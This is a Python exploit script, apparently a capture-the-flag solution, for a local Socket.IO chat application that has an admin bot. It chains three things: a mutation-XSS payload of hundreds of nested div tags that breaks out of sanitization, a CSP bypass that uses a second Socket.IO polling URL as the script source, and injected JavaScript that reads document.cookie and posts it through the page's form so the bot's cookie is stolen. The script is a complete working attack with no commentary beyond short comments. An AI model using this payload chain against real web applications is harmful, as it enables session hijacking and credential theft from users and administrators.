from urllib.parse import urlencode
from uuid import uuid4
import requests
import json
import re

HOST = "http://localhost:3000"


class SocketIOClient:
    def __init__(self):
        r = requests.get(HOST + "/socket.io/",
                         params={"EIO": "4", "transport": "polling"})
        r.raise_for_status()
        self.sid = json.loads(r.text[1:])["sid"]

    @property
    def url(self):
        params = {"EIO": "4", "transport": "polling", "sid": self.sid}
        return HOST + "/socket.io/?" + urlencode(params)

    def send(self, data):
        r = requests.post(HOST + "/socket.io/",
                          params={"EIO": "4", "transport": "polling", "sid": self.sid}, data=data)
        r.raise_for_status()
        return r.text

    def recv(self):
        r = requests.get(self.url)
        r.raise_for_status()
        code, json_data = re.match(r'(\d+)(.*)', r.text).groups()
        try:
            json_data = json.loads(json_data)
        except json.JSONDecodeError:
            pass
        return int(code), json_data


def invite_bot(channelId):
    data = {
        "channel": channelId,
    }
    r = requests.post(HOST + "/bot", data=data)
    r.raise_for_status()


if __name__ == '__main__':
    # Create session
    client = SocketIOClient()
    client.send('40')
    print(client.recv())
    # Create channel
    channelId = str(uuid4())
    print(f"{channelId=}")
    # Join channel
    client.send('42' + json.dumps(["join_channel",
                {"channelId": channelId, "username": "hacker"}]))
    print(client.recv())

    # Trigger bot to join the channel
    invite_bot(channelId)

    print(client.recv())  # join message
    print(client.recv())  # updated user list

    # Send Mutation XSS preparation
    payload = f'{"<div>"*510}<table><tr><td><iframe id="chat-messages">'
    client.send('42' + json.dumps(["send_message", payload]))

    # Prepare CSP Bypass
    client_xss = SocketIOClient()
    client_xss.send(
        "40/(top.document.querySelector('form input').value=document.cookie)-top.document.querySelector('form button').click(),")

    # Trigger XSS
    payload = f"""<a id="</iframe><iframe srcdoc='<script/src={client_xss.url}></script>'>">"""
    client.send('42' + json.dumps(["send_message", payload]))
    print(client.recv())
    print(client.recv())
    print(client.recv())
